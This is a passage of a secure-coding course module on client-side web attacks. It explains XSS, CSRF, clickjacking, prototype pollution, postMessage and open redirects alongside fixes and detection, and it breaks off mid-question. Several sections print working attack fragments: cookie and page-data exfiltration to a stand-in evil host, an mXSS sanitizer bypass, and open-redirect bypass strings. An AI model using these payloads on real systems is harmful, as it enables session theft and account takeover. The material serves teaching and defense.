# Module 08 — Client-Side Attacks

> Your server can be flawless and your users can still be robbed in their own browsers. Client-side attacks abuse the fact that a browser runs code from your origin with your users' authority. If an attacker can get *their* code into your origin (XSS, DOM XSS, prototype-pollution gadgets), or get the browser to *send* requests on the user's behalf (CSRF), or *render* your page under their control (clickjacking), the server sees perfectly authenticated, perfectly normal requests. This module goes from the HTML parser upward: output contexts and why "escape everything" is not one rule but five; sanitizers and why they fight mutation XSS; Trusted Types as the type-system fix for DOM XSS; CSRF and its three modern defenses; and the JavaScript-specific bugs (prototype pollution, `postMessage`, open redirects) that come with rich front-ends.

## Learning objectives
- **Explain** reflected, stored and DOM-based XSS in terms of sources, sinks and the browser's parsing pipeline.
- **Apply** the correct encoding for each output context: HTML text, attribute, URL, JavaScript string, CSS, and data inside `<script>`.
- **Exploit** stored XSS in a two-context template, and **patch** it with contextual encoding plus a strict CSP.
- **Explain** how HTML sanitizers like DOMPurify work, what mutation XSS is, and when to use a sanitizer instead of encoding.
- **Design** a Trusted Types rollout to eliminate DOM XSS sinks.
- **Exploit** CSRF from cross-site and same-site positions, and **patch** it with SameSite cookies, Origin/Fetch-Metadata checks and synchronizer tokens.
- **Explain** clickjacking and frame-busting, `postMessage` origin bugs, and open redirects, and where each appears in OAuth flows.
- **Exploit** server-side prototype pollution in Node and **patch** both the pollution source and the gadget.

## Prerequisites
- Module 06 (SOP, cookies, CSP basics, Fetch Metadata).
- Python 3.10+; Node 18+ for the prototype pollution lab (`/opt/node22/bin/node` in the course image).

---

## 1. Mental model: the browser is an interpreter you share with the attacker

```
   server response bytes
          │
          ▼
 ┌──────────────────┐  tokenizer states: data, tag open, attribute value (dq/sq/unquoted),
 │ HTML tokenizer   │  RCDATA (<textarea>, <title>), RAWTEXT (<style>), script data, ...
 └────────┬─────────┘
          ▼
 ┌──────────────────┐   builds the DOM; "adoption agency", foster parenting,
 │ tree builder     │   namespace switches (SVG/MathML) → where mXSS lives
 └────────┬─────────┘
          ▼
 ┌──────────────────────────────────────────────────────────────┐
 │ DOM ──► URL parser (href/src) ──► JS engine (script, on*,      │
 │                                   javascript:, eval, setTimeout(str))
 │     ──► CSS parser (style, url(), expression() in old IE)       │
 └──────────────────────────────────────────────────────────────┘
          ▲
          │ client-side JS later writes MORE input into the DOM:
          │ el.innerHTML = location.hash  ← DOM XSS (server never sees it)
```

**XSS = attacker-controlled data reaches a sink that the browser treats as code, in your origin.** Each arrow above is a different parser with different metacharacters. That is why output encoding is *contextual*: the encoding must match the parser state at the exact point where the data lands.

| Variant | Where the payload lives | Who processes it | Server sees payload? |
|---|---|---|---|
| Reflected | Request (query, path, form) → echoed in the response | Server template → browser HTML parser | Yes, on the same request |
| Stored | Database (comment, profile, filename) → rendered later for other users | Server template → browser | Yes, when stored |
| DOM-based | URL fragment, `postMessage`, `localStorage`, `window.name` → client JS → sink | Client JS only | Often **no** (fragments never leave the browser) |
| Blind (stored) | Payload fires in an internal tool (admin panel, log viewer, support desk) | Someone else's browser, later | Yes; you only learn via a callback |

> **Interview tip:** Define XSS by impact, not by `alert(1)`: "an attacker runs JavaScript in the victim's session on our origin, so they can do anything the user can: read the page, call APIs with the user's cookies, change the password, exfiltrate data. HttpOnly only prevents reading the cookie, not using the session."

---

## 2. Reflected and stored XSS

### 2.1 How it works / breaks
```python
# Reflected
@app.get("/search")
def search():
    q = request.args.get("q", "")
    return f"<h1>Results for {q}</h1>"           # ✘ element content, no encoding
# GET /search?q=<script>fetch('//evil/c?'+document.cookie)</script>

# Stored (Lab 08.1)
f'<span class="author" title="{c["author"]}">{c["author"]}</span><p class="text">{c["text"]}</p>'
# author = "><svg onload=alert(document.domain)>     (attribute → element breakout)
# author = " onmouseover="alert(1)" x="               (stay in tag, add handler)
```

### 2.2 Exploit: what attackers actually do with XSS
```js
// 1. Read anything on the page / same-origin APIs as the user
fetch('/api/me', {credentials: 'include'}).then(r => r.text())
  .then(t => navigator.sendBeacon('https://evil.example/x', t));
// 2. Act as the user (CSRF tokens are readable from the DOM)
const tok = document.querySelector('[name=csrf_token]').value;
fetch('/account/email', {method: 'POST', body: new URLSearchParams({email: 'attacker@evil', csrf_token: tok})});
// 3. Persist: register a service worker (if a same-origin JS upload path exists), poison localStorage,
//    or keyjack credential fields; phish with a pixel-perfect fake login form on the real origin.
```

### 2.3 Patched code
```python
import html
e = lambda s: html.escape(s, quote=True)          # & < > " '  → entities
f'<span class="author" title="{e(author)}">{e(author)}</span><p class="text">{e(text)}</p>'
```
And at the framework level: use auto-escaping templates (Jinja2 `autoescape=True`, React JSX, Go `html/template`, Rails ERB by default) and *never* their escape hatches with user data: `|safe`, `Markup()`, `dangerouslySetInnerHTML`, `v-html`, `[innerHTML]`, `raw`, `html_safe`, `template.HTML`.

**Why the patch works:** encoded characters are emitted by the tokenizer as character data. `&lt;` can never begin a tag, and `&quot;` can never close an attribute value.
**What it doesn't cover:** the URL, JS and CSS contexts (§3), DOM XSS (§4), and HTML you *intend* to render (§5).

### 2.4 How to detect it in production
CSP `report-to` violations (`script-src-elem`, `script-src-attr`); WAF logs with `<script`, `onerror=`, `javascript:`; blind-XSS canaries in support tooling; DAST with unique markers; SAST rules for `|safe`/`dangerouslySetInnerHTML` with non-constant data.

---

## 3. Output contexts and encoding rules

This table is the core of XSS prevention. Learn it.

| # | Context | Example | Encoding / rule | Classic failure |
|---|---|---|---|---|
| 1 | HTML element content | `<p>{x}</p>` | HTML entity encode `& < > " '` | none if encoded |
| 2 | Quoted attribute | `<input value="{x}">` | HTML entity encode (incl. the quote char) | single-quoted attr + encoder that skips `'` |
| 3 | **Unquoted** attribute | `<input value={x}>` | Don't. Always quote. (Space, `/`, `>` and more end the value) | `x onfocus=alert(1) autofocus` |
| 4 | URL attribute | `<a href="{x}">`, `src`, `action`, `formaction` | Validate **scheme** allowlist (`https:`, `mailto:`) on the *parsed* URL, then attribute-encode; percent-encode components you build | `javascript:alert(1)`, `JaVaScRiPt:`, `java\tscript:`, `data:text/html,...` |
| 5 | JS string inside `<script>` | `var n = "{x}";` | JS-escape with `\xHH`/`\uHHHH` for all non-alphanumerics, and **also** make sure `</script>` can't appear | `</script><script>alert(1)</script>`: the HTML parser ends the script block before JS ever runs |
| 6 | Data blob for JS | `<script>window.DATA = {x}</script>` | `json.dumps(x)` + replace `<`, `>`, `&`, U+2028/2029 with `\uXXXX`; or put it in `<script type="application/json" id=d>` and `JSON.parse(d.textContent)` | Raw JSON containing `</script>` |
| 7 | Event handler attribute | `<div onclick="go('{x}')">` | Two parsers: HTML-attribute decoding happens *first*, so `&#39;` turns back into `'` before JS sees it. Avoid; bind handlers in JS | `&#39;);alert(1)//` |
| 8 | CSS | `<div style="color: {x}">` | Strict allowlist (e.g. a `#hex` regex) | `red; background:url(//evil/leak?...)`, CSS-based data exfiltration |
| 9 | `<textarea>`, `<title>` (RCDATA) | `<textarea>{x}</textarea>` | HTML encode | `</textarea><script>...` |
| 10 | HTML comments, `<style>`, `<script>` with HTML-encoding | any | Not a safe place for user data at all | |

**The double-parsing trap (context 7):**
```html
<a onclick="search('{{ q|e }}')">    with q = ');alert(1)//
HTML-encoded:   search('&#39;);alert(1)//')
attribute value after HTML decoding → search('');alert(1)//')   ← JS parser sees a broken-out string
```
HTML encoding is wrong for the inner (JS) context, and JS escaping alone is wrong for the outer (attribute) context. The fix is to not mix contexts: `<a data-q="{{ q|e }}">` plus `el.addEventListener('click', () => search(el.dataset.q))`.

> **Pitfall:** `urllib.parse.quote()` / `encodeURIComponent()` is *not* XSS protection for `href`. `javascript:alert(1)` survives URL encoding of its path just fine. The scheme check is what matters.

```python
from urllib.parse import urlsplit
def safe_href(url: str) -> str:
    u = urlsplit(url.strip())
    if u.scheme.lower() not in ("http", "https", "mailto") and not (u.scheme == "" and url.startswith("/") and not url.startswith("//")):
        return "#"
    return html.escape(url, quote=True)
```

---

## 4. DOM-based XSS

### 4.1 How it works: sources and sinks entirely in the browser
```
SOURCES (attacker-influenced)          SINKS (interpret strings as code/markup)
location.hash / search / href          element.innerHTML / outerHTML / insertAdjacentHTML
document.referrer                      document.write / writeln
window.name                            eval, new Function, setTimeout("str"), setInterval("str")
postMessage event.data                 element.setAttribute('on*', ...), el.src/href = "javascript:..."
localStorage / sessionStorage          jQuery $(html), .html(), .append(html)
document.cookie                        location = / location.href = (javascript: URLs)
URL params read by SPA routers         script.src = ..., script.text = ...
                                       React dangerouslySetInnerHTML, Vue v-html, Angular bypassSecurityTrust*
```

**Vulnerable**
```js
// "Welcome back, <name>" from the fragment: https://app/#name=<img src=x onerror=alert(1)>
const name = decodeURIComponent(location.hash.split("name=")[1] || "");
document.getElementById("greet").innerHTML = "Welcome back, " + name;
```
**Patched**
```js
document.getElementById("greet").textContent = "Welcome back, " + name;   // text sink, never parsed as HTML
```
Note: `innerHTML` does not execute `<script>` elements it inserts, but it *does* run event handlers (`<img onerror>`, `<svg onload>`). That is why payloads use those.

### 4.2 Trusted Types: the type-system fix
Trusted Types (a W3C spec, implemented in Chromium-based browsers since 83, with Firefox and Safari support arriving more recently) makes dangerous sinks **refuse plain strings**:
```
Content-Security-Policy: require-trusted-types-for 'script'; trusted-types app-sanitizer
```
```js
// Only this policy can mint TrustedHTML. Review this one function instead of every innerHTML in the codebase.
const policy = trustedTypes.createPolicy("app-sanitizer", {
  createHTML: (s) => DOMPurify.sanitize(s, {RETURN_TRUSTED_TYPE: false}),
});
el.innerHTML = policy.createHTML(userHtml);   // OK
el.innerHTML = userHtml;                       // TypeError + CSP violation report
```
Why it matters: DOM XSS is a *data-flow* problem spread across a large codebase. Trusted Types turns it into a *type* problem that the browser enforces at runtime, and that you can audit by grepping for `createPolicy`. Roll it out with `Content-Security-Policy-Report-Only: require-trusted-types-for 'script'` first and collect violations. Google reported that Trusted Types plus strict CSP essentially eliminated DOM XSS in applications that adopted them.

### 4.3 How to detect DOM XSS
Trusted Types violation reports in production; DOM-Invader-style instrumentation (Burp) in testing; SAST for sources flowing to sinks (Semgrep/CodeQL JS rules); code review grep for `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `dangerouslySetInnerHTML`, `v-html`.

---

## 5. Sanitizers: when users are *supposed* to send HTML

Rich-text comments, Markdown output and email rendering need HTML to survive *partially*. Encoding would destroy it, so you **sanitize**: parse, walk the tree, keep allowlisted elements and attributes, and serialize.

### 5.1 How DOMPurify works
```
input string ─► browser's own HTML parser (DOMParser / <template>)  ← parse like the browser will
            ─► walk the DOM tree:
                 element not in ALLOWED_TAGS  → remove (or keep content)
                 attribute not in ALLOWED_ATTR → remove; on* always removed
                 URL attributes                → scheme allowlist (no javascript:/data: except safe images)
                 namespace confusion checks    → SVG/MathML elements in the wrong namespace removed
                 DOM clobbering checks          → id/name values like "attributes", "createElement" removed
            ─► serialize (or return a DOM node / TrustedHTML)
```
Key design choice: DOMPurify uses **the browser's parser**, so what it sanitizes is the same tree the browser builds. Server-side sanitizers that use a *different* parser (regex, an XML parser, an old HTML parser) suffer from parser differentials.

### 5.2 How it breaks: mutation XSS (mXSS)
Serializing a DOM and re-parsing it doesn't always give the same DOM. Namespace switches (`<svg>`, `<math>`), `<noscript>` (parsed differently with scripting on or off), `<style>` inside foreign content, and `<table>` foster-parenting can turn an inert tree into an active one after `innerHTML = sanitized`:
```html
<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>
<!-- sanitizer's tree: the <img> is text inside <style>  → "safe" -->
<!-- after serialize + re-parse by innerHTML: <style> ends up in the HTML namespace differently → <img> becomes an element → fires -->
```
(Pattern from Michał Bentkowski's 2020 namespace-confusion bypass of DOMPurify < 2.0.17, one of a family of mXSS bypasses that began with his 2019 bypass of 2.0.0.) Defenses: keep DOMPurify up to date; sanitize **as close to the sink as possible**; return a DOM fragment or TrustedHTML instead of a string to avoid the re-parse; never modify sanitized HTML afterwards (string concatenation, regex "cleanup").

**Server-side:** in Python use `nh3` (a Rust `ammonia` binding). `bleach` is deprecated. In Java, use the OWASP Java HTML Sanitizer. Use a minimal allowlist (`b i em strong a[href] p ul ol li code pre`) and render user content in a sandboxed `<iframe>` or on a separate *user-content origin* when possible.

---

## 6. CSP as an XSS mitigation (recap from Module 06)

Strict CSP (`script-src 'nonce-R' 'strict-dynamic'; object-src 'none'; base-uri 'none'`) blocks injected `<script>`, inline handlers and `javascript:` URLs, which covers all five payloads in Lab 08.1. Use the lab's checker to see this: remove the escaping from the patched server and rerun the exploit. Every sink is still found, and every one is reported as **blocked by CSP**.

What CSP does **not** stop:
- HTML injection for phishing or UI redress (a fake login form needs no script).
- **Dangling markup injection**: `<img src='https://evil/?` swallows the following page content (including CSRF tokens) into a URL until the next `'`. Chrome blocks URLs containing raw `\n` and `<`, which limits this.
- Script gadgets: trusted libraries that read DOM attributes and evaluate them.
- DOM XSS through a sink in your *own* nonce'd script (that's what Trusted Types is for).
- Abuse of the user's session through form auto-submit if any inline JS is allowed.

---

## 7. Cross-Site Request Forgery (CSRF)

### 7.1 How it works
SOP stops `evil.example` from *reading* your responses, but not from making the browser *send* requests to you. Cookies are attached automatically (ambient authority), subject to SameSite.

```
victim (logged in to bank)                attacker page https://evil.example
        │  visits                                   │
        │ ◄──────────────────────────────────────── │  <form action=https://bank/transfer method=POST>
        │                                           │   <input name=to value=mallory> ...
        │                                           │  <script>form.submit()</script>
        │ POST /transfer  Cookie: session=VICTIM  ──────────────────────────► bank: "valid session → do it"
```

### 7.2 Attack surface and preconditions
1. A state-changing action with **only ambient credentials** (cookies, HTTP auth, client certs, Kerberos/NTLM, IP-based trust).
2. Request parameters the attacker can predict (no secret per-session token).
3. A request shape a cross-site page can produce: form POST (urlencoded, multipart, `text/plain`), GET via `<img>`/navigation. A JSON body with `Content-Type: application/json` requires CORS preflight, so it needs a CORS misconfiguration too, or a server that accepts `text/plain` and parses it as JSON anyway.

Variants: **login CSRF** (log the victim into the *attacker's* account so their later actions, such as saving a card or search history, land in the attacker's account); **CSRF on GET** (`<img src=/admin/delete?id=1>`); **same-site CSRF** from a compromised or user-content subdomain, which ignores SameSite.

### 7.3 The three modern defenses (Lab 08.2 implements all three)

**(a) SameSite cookies** (browser-enforced; see the Module 06 table).
```
Set-Cookie: __Host-session=…; Path=/; Secure; HttpOnly; SameSite=Lax
```
Lax blocks cross-site POST and subresource requests. It does not block same-site attackers, top-level GETs, or (for cookies *without* an explicit SameSite) Chrome's 2-minute Lax+POST window.

**(b) Origin / Fetch Metadata verification** (server-enforced, no state):
```python
def origin_ok(req):
    origin = req.headers.get("Origin")
    if origin is not None and origin != APP_ORIGIN:            # exact origin, not site
        return False
    site = req.headers.get("Sec-Fetch-Site")
    if site is not None and site not in ("same-origin",):       # add "none" for user-typed navigations if needed
        return False
    return True
```
Browsers send `Origin` on CORS requests and on all POSTs (and other non-GET/HEAD requests), but not on a plain cross-site GET navigation or `<img>` load. Page JavaScript can't forge either header. The limitation: old browsers and some privacy extensions strip them, so "absent" must not mean "allowed" for high-value actions, which is why (c) exists.

**(c) Synchronizer token**: a secret, per-session (or per-request) value in the form, verified server-side:
```python
csrf_token = hmac.new(CSRF_KEY, session_id.encode(), hashlib.sha256).hexdigest()
# render:  <input type="hidden" name="csrf_token" value="{csrf_token}">
# verify:  hmac.compare_digest(form["csrf_token"], csrf_token)
```
The attacker can't read it (SOP). The HMAC binding means the attacker's *own* valid token is useless for the victim. Alternatives: **signed double-submit cookie** (token in a cookie and in a header/body, with the cookie HMAC-bound to the session; *unsigned* double-submit is broken by cookie tossing from subdomains); **custom request header** for XHR-only APIs (`X-Requested-With`, which forces a preflight cross-origin).

**Why the combination is sufficient:** each defense removes a different capability. The cross-site attacker loses the cookie, the same-site attacker fails the exact-origin check, and the legacy-browser same-site attacker lacks the token. **Not covered:** XSS on your origin (it can read tokens and sends the right Origin), and state-changing GETs.

### 7.4 How to detect it in production
Count CSRF-check failures by reason and by `Origin`; alert on `Sec-Fetch-Site: cross-site` POSTs reaching state-changing routes; watch for bursts of identical state changes (same `to` account) from many users.

---

## 8. Clickjacking (UI redressing)

### 8.1 How it works
The attacker frames your page invisibly over a decoy and gets the victim to click your button:
```html
<style>
  iframe { position:absolute; top:-420px; left:-80px; width:1000px; height:900px; opacity:0.0001; z-index:2 }
  button { position:absolute; top:40px; left:40px; z-index:1 }
</style>
<button>Click to claim your prize</button>
<iframe src="https://bank.example/settings/delete-account"></iframe>
```
The click lands on the real, authenticated "Delete account" button in the transparent frame. Variants: multi-step (drag and drop, double-click timing), cursorjacking, and permission prompts (camera, OAuth "Allow" buttons).

### 8.2 Patched
```
Content-Security-Policy: frame-ancestors 'none'          # or 'self' / explicit partner origins
X-Frame-Options: DENY                                     # legacy browsers
```
Plus `SameSite=Lax/Strict` cookies: a cross-site iframe doesn't receive Lax cookies, so the framed page renders logged-out. For OAuth consent and payment confirmations, also require an explicit re-interaction (e.g. ignore clicks within N ms of the page becoming visible; see the Intersection Observer v2 visibility check).

**Why it works:** the browser refuses to render your document inside a disallowed ancestor, so there is nothing to click. JavaScript "frame-busting" (`if (top !== self) top.location = self.location`) is bypassable (sandboxed iframes without `allow-top-navigation`, the `onbeforeunload` trick, double framing). Use headers.

**Detection:** CSP `frame-ancestors` violation reports; `Sec-Fetch-Dest: iframe` requests for sensitive pages from cross-site.

---

## 9. Prototype pollution

### 9.1 How it works
JavaScript objects inherit properties through a prototype chain. Plain objects inherit from `Object.prototype`. If attacker-controlled *keys* can write through `__proto__` (or `constructor.prototype`), they add properties to `Object.prototype`, and every object in the realm (process or page) inherits them:
```
payload: {"__proto__": {"isAdmin": true}}
                │ JSON.parse → own key "__proto__"
                ▼
deepMerge(settings, payload):
   key "__proto__" → target["__proto__"]  ← getter returns Object.prototype
   deepMerge(Object.prototype, {"isAdmin": true}) → Object.prototype.isAdmin = true
                ▼
const session = { user: "guest" };  session.isAdmin  → true (inherited)  → admin
```

### 9.2 Sources and gadgets
- **Sources** (where pollution happens): recursive merge/extend/clone (`lodash.merge` < 4.17.11, `jQuery.extend(true)` < 3.4.0, `hoek`, `deep-extend`), path setters (`_.set(obj, "a.__proto__.b", v)`, `dot-prop`, `object-path`), query-string parsers (`qs` with `a[__proto__][b]=1` in old versions), and on the client, URL fragment/param parsers.
- **Gadgets** (where an inherited property changes behaviour): authorization checks on optional properties (`if (user.isAdmin)`); options objects (`spawn(cmd, args, {})` reading `shell`, `env`, `argv0`, which have led to RCE); template engines (EJS `outputFunctionName`, Pug `block`, Handlebars compiler options); client-side libraries turning a polluted `innerHTML`/`srcdoc`/`src` default into DOM XSS (see the BlackFan "client-side prototype pollution" gadget collection).

### 9.3 Vulnerable / patched (Lab 08.3)
```js
// Vulnerable
for (const key in source) {
  if (isObject(source[key])) { if (!isObject(target[key])) target[key] = {}; deepMerge(target[key], source[key]); }
  else target[key] = source[key];
}
// Patched
const FORBIDDEN = new Set(['__proto__', 'constructor', 'prototype']);
for (const key of Object.keys(source)) {
  if (FORBIDDEN.has(key)) continue;
  ... recurse only into plain objects, new intermediates = Object.create(null) ...
}
// and fix the gadget:
const isAdmin = (s) => Object.hasOwn(s, 'isAdmin') && s.isAdmin === true;
```
Hardening: `Map` for user-keyed data; schema validation that rejects unknown keys; `Object.freeze(Object.prototype)` (test it); `node --disable-proto=delete`; Deno and some runtimes disable `__proto__` by default.

**Detection:** inputs containing `__proto__` / `constructor` / `prototype`; a runtime canary comparing `Object.getOwnPropertyNames(Object.prototype)` against a startup snapshot; SCA for vulnerable merge libraries.

---

## 10. `postMessage` bugs

### 10.1 How it works
`window.postMessage(data, targetOrigin)` is the sanctioned cross-origin channel between windows and frames. Two sides, two classic bugs:

```js
// RECEIVER bug: no origin check → any site that can get a window handle (open/iframe us) can drive us
window.addEventListener("message", (e) => {
  document.getElementById("preview").innerHTML = e.data.html;      // ✘ + DOM XSS sink
  if (e.data.action === "setToken") localStorage.token = e.data.token;
});

// SENDER bug: '*' target → the token goes to whoever is currently loaded in that frame/window
popup.postMessage({ token: accessToken }, "*");                     // ✘ attacker navigated the popup
```
Broken origin checks are as common as missing ones:
```js
if (e.origin.indexOf("example.com") > -1)          // https://example.com.evil.net passes
if (e.origin.startsWith("https://example.com"))    // https://example.com.evil.net passes
if (/https:\/\/.*\.example\.com/.test(e.origin))   // unanchored, unescaped dot
```

### 10.2 Patched
```js
const TRUSTED = new Set(["https://app.example.com", "https://widgets.example.com"]);
window.addEventListener("message", (e) => {
  if (!TRUSTED.has(e.origin)) return;                       // exact origin match
  if (e.source !== expectedFrame.contentWindow) return;     // and the expected window
  const msg = validate(e.data);                             // schema-validate the data
  if (!msg) return;
  preview.textContent = msg.text;                            // safe sink
});
otherWindow.postMessage(payload, "https://app.example.com"); // explicit target origin
```
**Detection:** grep for `addEventListener("message"` without `e.origin`, and for `postMessage(..., "*")` carrying secrets; Burp DOM Invader's postMessage tracing.

---

## 11. Open redirects

### 11.1 How it works / breaks
```python
@app.get("/login")
def login():
    ...
    return redirect(request.args.get("next", "/"))      # ✘ /login?next=https://evil.example
```
Open redirects are "low severity" on their own (phishing credibility, since the link starts with your domain), but they are **key links in chains**:
- **OAuth token theft** (Module 09): if `redirect_uri` validation allows any path on your domain, `https://client.example/redirect?url=https://evil` forwards the authorization code or token (fragment tokens survive redirects) to the attacker.
- **SSRF filter bypass** (Module 10): the allowlisted host redirects to `169.254.169.254`.
- **CSP bypass** with allowlisted hosts that redirect, and **SameSite bypass** (a cross-site → same-site hop via a client-side redirect gadget makes the final request same-site).
- `javascript:` redirect targets in client-side routers become DOM XSS.

Bypass payloads for naive checks: `//evil.example`, `/\evil.example`, `https:evil.example`, `https://good.example@evil.example`, `https://good.example.evil.example`, `%2F%2Fevil.example`, `\/\/evil.example`, `/%09/evil.example`.

### 11.2 Patched
```python
def safe_next(target: str) -> str:
    if not target or not target.startswith("/") or target.startswith(("//", "/\\")) or any(c in target for c in "\\\r\n\t"):
        return "/"
    return target                                  # same-origin relative path only
```
Better: redirect to a server-side **identifier** (`?next=orders`) mapped to a path, or sign the `next` value (HMAC) when it's generated. For OAuth, exact `redirect_uri` matching (Module 09).

**Detection:** logs of redirects whose `Location` host differs from yours; referral spikes from your redirect endpoint in phishing reports.

---

## 12. Other client-side classes worth knowing

| Class | Mechanism | Defense |
|---|---|---|
| **DOM clobbering** | HTML with `id`/`name` creates global variables and form properties: `<form id=config><input name=apiUrl value=//evil>` makes `window.config.apiUrl` attacker-controlled when code does `window.config || defaults` | Don't read config from globals; DOMPurify's `SANITIZE_DOM`; `const` declarations |
| **XS-Leaks** | Cross-site observation of side effects (frame counts, timing, error events, cache probing) leaks "is logged in", search results, etc. | SameSite, COOP, CORP, Fetch Metadata isolation policy (Module 06) |
| **CSS injection** | Attribute selectors exfiltrate tokens char by char: `input[value^=a]{background:url(//evil/a)}` | Never let users inject CSS; CSP `style-src`; the token-in-DOM limitation |
| **Tabnabbing** | `window.opener.location = phishing` from a page opened with `target=_blank` | Browsers now imply `rel=noopener` for `target=_blank`; COOP `same-origin` |
| **Service worker abuse** | XSS + a same-origin JS file upload → register a persistent SW that intercepts all requests | Serve uploads from a separate origin; `Service-Worker-Allowed` scope; CSP `worker-src` |
| **Client-side template injection** | AngularJS `{{constructor.constructor('alert(1)')()}}` in server-rendered HTML within an `ng-app` | Don't mix server templates with client template syntax; `ng-non-bindable` |
| **Cache-based/stale UI attacks** | Sensitive pages restored from bfcache after logout | `Cache-Control: no-store` on authenticated pages; `Clear-Site-Data` on logout |
| **Third-party script compromise** | Analytics/chat widgets run with full origin privileges (Magecart, Polyfill.io in 2024) | Self-host, Subresource Integrity (`integrity="sha384-..."`), CSP, iframe isolation for widgets |

> **In production:** Inventory every third-party script on authenticated pages. Each one is code running as your users. The 2024 polyfill.io domain takeover shipped malicious JS to sites that had loaded the script for years. SRI would have blocked the modified file, and so would self-hosting.

---

## 13. Worked example: from finding to fix in a review

A pull request adds a "share your profile" page. The diff:

```js
// profile.js
const params = new URLSearchParams(location.search);
document.querySelector("#bio").innerHTML = params.get("bio");                      // (1)
document.querySelector("#site").href = params.get("site");                         // (2)
window.addEventListener("message", e => { if (e.origin.includes("partner.com"))    // (3)
  document.querySelector("#badge").innerHTML = e.data; });
fetch("/api/profile", {method: "POST", body: JSON.stringify(state),
                       headers: {"Content-Type": "text/plain"}});                  // (4)
```

| # | Bug | Exploit | Fix |
|---|---|---|---|
| 1 | DOM XSS: URL param → `innerHTML` | `?bio=<img src=x onerror=...>` | `textContent`; or DOMPurify behind a Trusted Types policy |
| 2 | `javascript:` URL into `href` | `?site=javascript:fetch(...)` | Parse with `new URL()`, allow only `http:`/`https:` |
| 3 | Substring origin check + HTML sink | Host a page on `partner.com.evil.io`, frame the profile, post HTML | Exact origin set; `textContent`; validate `e.source` |
| 4 | `text/plain` "JSON" POST avoids preflight, so it is CSRF-able if the server parses the body as JSON with cookie auth | Cross-site form with `enctype=text/plain` crafting `{"x":"=..."}` | Require `application/json` *and* CSRF token/Origin check |

Then add guardrails so the next PR can't reintroduce them: CSP with Trusted Types in report-only, an ESLint rule (`no-unsanitized`), and a Semgrep rule for `.includes(` / `.indexOf(` on `e.origin`.

---

## Defense-in-depth summary

| Control | Layer | Stops | Does NOT stop |
|---|---|---|---|
| Auto-escaping templates + contextual encoding | Server render | Reflected/stored XSS in HTML/attribute contexts | URL/JS/CSS contexts handled wrongly; escape hatches (`|safe`); DOM XSS |
| URL scheme allowlist | Server/client | `javascript:`/`data:` URL XSS, open-redirect-to-script | Same-origin malicious paths |
| HTML sanitizer (DOMPurify/nh3) | Client/server | XSS in intentionally rich HTML | mXSS when outdated or when output is modified after sanitizing |
| Trusted Types | Browser (via CSP) | DOM XSS via `innerHTML`, `eval`, script URLs | Logic bugs in your policy; non-sink abuses |
| Strict CSP (nonce + strict-dynamic) | Browser | Execution of injected scripts/handlers | HTML-only injection (phishing, dangling markup), gadgets |
| `HttpOnly` | Browser | Session cookie theft via XSS | Session riding via XSS |
| SameSite=Lax/Strict | Browser | Cross-site CSRF, framed authenticated UIs | Same-site attackers, state-changing GET |
| Origin / Fetch Metadata checks | Server | CSRF incl. same-site, XSSI, cross-site subresource abuse | XSS; old browsers (fail-open) |
| Synchronizer / signed double-submit token | Server | CSRF incl. legacy browsers | XSS (tokens are readable) |
| `frame-ancestors` / XFO | Browser | Clickjacking | — |
| Exact-origin `postMessage` checks + `e.source` | Client | Cross-window injection/data theft | XSS on a trusted origin |
| Safe merge / `Map` / freeze prototypes | Server/client JS | Prototype pollution sources | Gadgets reached by other sources (fix gadgets too) |
| SRI + self-hosting third-party JS | Build/browser | Compromised CDN/third party | Malicious first-party code |

## Common mistakes engineers make
1. **One escaping function for every context**: HTML-escaping into `href`, JS strings, or `onclick` attributes.
2. **Escape hatches** (`|safe`, `dangerouslySetInnerHTML`, `v-html`) applied to "trusted" data that turns out to include user fields.
3. **Sanitizing on input and storing "clean" HTML**, then later concatenating or re-rendering it in another context. Store raw; encode or sanitize at output.
4. **Regex-based HTML sanitizers** or blocklists (`<script>` removed, `<svg onload>` not).
5. **Thinking HttpOnly "fixes" XSS.** It only stops cookie theft.
6. **CSRF protection only on forms, not on JSON/AJAX endpoints**, or tokens validated only when present (`if token and token != expected`).
7. **Relying solely on SameSite** and forgetting same-site subdomains and GET endpoints.
8. **Unsigned double-submit cookies**, which fall to cookie tossing.
9. **`postMessage` origin checks with `indexOf`/`startsWith`/unanchored regex**, or sending secrets to `'*'`.
10. **Merging request JSON into objects** (`Object.assign(user, req.body)`, deep merge) without key filtering. That is prototype pollution, and mass assignment too (Module 09).
11. **JS frame-busting instead of `frame-ancestors`.**
12. **Loading third-party scripts on authenticated pages** without SRI or isolation.

## Labs

| Lab | What you do | Difficulty | Time |
|---|---|---|---|
| [08.1 Stored XSS](labs/stored-xss-comments/LAB.md) | Five payloads across element, attribute and URL contexts; patch with contextual encoding + nonce CSP; the test parses rendered HTML and evaluates CSP | ★★☆☆☆ | 45–60 min |
| [08.2 CSRF bank transfer](labs/csrf-bank-transfer/LAB.md) | Cross-site and same-site forged transfers through a simulated browser; patch with SameSite + Origin/Fetch Metadata + HMAC token | ★★☆☆☆ | 45–60 min |
| [08.3 Prototype pollution](labs/prototype-pollution-merge/LAB.md) | Pollute `Object.prototype` via a Node deep-merge to become admin; patch the merge and the gadget | ★★★☆☆ | 45–60 min |

Run all of them: `make test-labs M=08`.

## Interview questions

<details><summary>1. Explain the difference between reflected, stored and DOM-based XSS, and why DOM XSS is often invisible to server-side defenses.</summary>

Reflected: the payload arrives in the request and is echoed in that same response. Stored: the payload is saved (DB, file, log) and served to other users later. DOM-based: client-side JavaScript reads an attacker-influenced source (`location.hash`, `postMessage`, `window.name`) and writes it into a dangerous sink (`innerHTML`, `eval`) entirely in the browser. DOM XSS is often invisible because sources like the URL fragment never reach the server, so server-side encoding, WAFs and logs never see the payload. Defenses must live in the client: safe sinks (`textContent`), sanitizers, and Trusted Types.
</details>

<details><summary>2. Why isn't html.escape() enough for `<a href="{{url}}">`?</summary>

HTML escaping protects the *attribute* context. It stops `"` from ending the attribute. But the attribute's value is then parsed as a URL, and `javascript:alert(1)` contains no characters that HTML escaping changes, so clicking it runs script. URL contexts need a scheme allowlist on the parsed URL (http, https, mailto, or relative paths) *and* attribute encoding. Watch for obfuscations the URL parser normalizes: case, leading whitespace, and embedded tabs and newlines (`java\tscript:`), which the WHATWG parser strips.
</details>

<details><summary>3. How do you safely put server data into an inline script?</summary>

